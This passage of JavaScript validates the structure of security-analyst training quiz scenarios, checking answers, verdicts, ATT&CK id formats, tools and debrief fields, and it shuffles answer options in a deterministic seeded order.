    if (!Array.isArray(q.answer) || !q.answer.length) p.push(`${qw}: no answer`);
    for (const a of q.answer ?? []) if (!oids.includes(a)) p.push(`${qw}: answer ${a} not among options`);
    if (q.type === "single" && q.answer?.length !== 1) p.push(`${qw}: single-choice needs exactly one answer`);
    if (q.type === "multi" && q.answer?.length >= q.options?.length) p.push(`${qw}: multi-select must have at least one wrong option`);
    if (!String(q.explanation ?? "").trim()) p.push(`${qw}: no explanation`);
    for (const o of q.options ?? []) {
      const m = String(o.text).match(/^(T\d{4}(?:\.\d{3})?)\s/);
      if (/^T\d/.test(o.text) && !m) p.push(`${qw}: malformed ATT&CK id in option "${o.text}"`);
    }
  }
  const vq = qs.find((q) => q.id === "verdict");
  if (!vq) p.push(`${where}: no verdict question`);
  else if (vq.answer[0] !== s.verdict) p.push(`${where}: verdict question answer ${vq.answer[0]} does not match verdict ${s.verdict}`);
  for (const id of s?.attack ?? []) if (!ATTACK_ID.test(id)) p.push(`${where}: bad ATT&CK id ${id}`);
  if (!Array.isArray(s?.tools) || !s.tools.length) p.push(`${where}: no tools listed`);
  for (const t of s?.tools ?? []) if (toolSlugs && !toolSlugs.has(t)) p.push(`${where}: tool ${t} not in TOOLS`);
  const d = s?.debrief;
  if (!d?.summary || !d?.evidence?.length || !d?.containment?.length) p.push(`${where}: debrief needs summary, evidence and containment`);
  return p;
}

/** ATT&CK ids used anywhere in a scenario: the attack list plus ids at the start of option texts. */
export function scenarioTechniques(s) {
  const ids = new Set(s.attack ?? []);
  for (const q of s.questions) for (const o of q.options) {
    const m = o.text.match(/^(T\d{4}(?:\.\d{3})?)\s/);
    if (m) ids.add(m[1]);
  }
  return [...ids];
}

/**
 * Display order for a question's options. The data lists the right answer first, so every question except the
 * verdict (always TP / FP / benign, in that order) is shuffled. Seeded from the question text, so the order is
 * the same on every visit and "Try again" does not reshuffle.
 */
export function displayOptions(q) {
  if (q.id === "verdict") return [...q.options];
  let seed = 2166136261;
  for (const ch of `${q.id}|${q.prompt}`) seed = Math.imul(seed ^ ch.charCodeAt(0), 16777619) >>> 0;
  const rand = () => {
    seed = (seed + 0x6d2b79f5) >>> 0;
    let t = Math.imul(seed ^ (seed >>> 15), seed | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
  const out = [...q.options];
  for (let i = out.length - 1; i > 0; i--) {
    const j = Math.floor(rand() * (i + 1));
    [out[i], out[j]] = [out[j], out[i]];
  }
  return out;
}
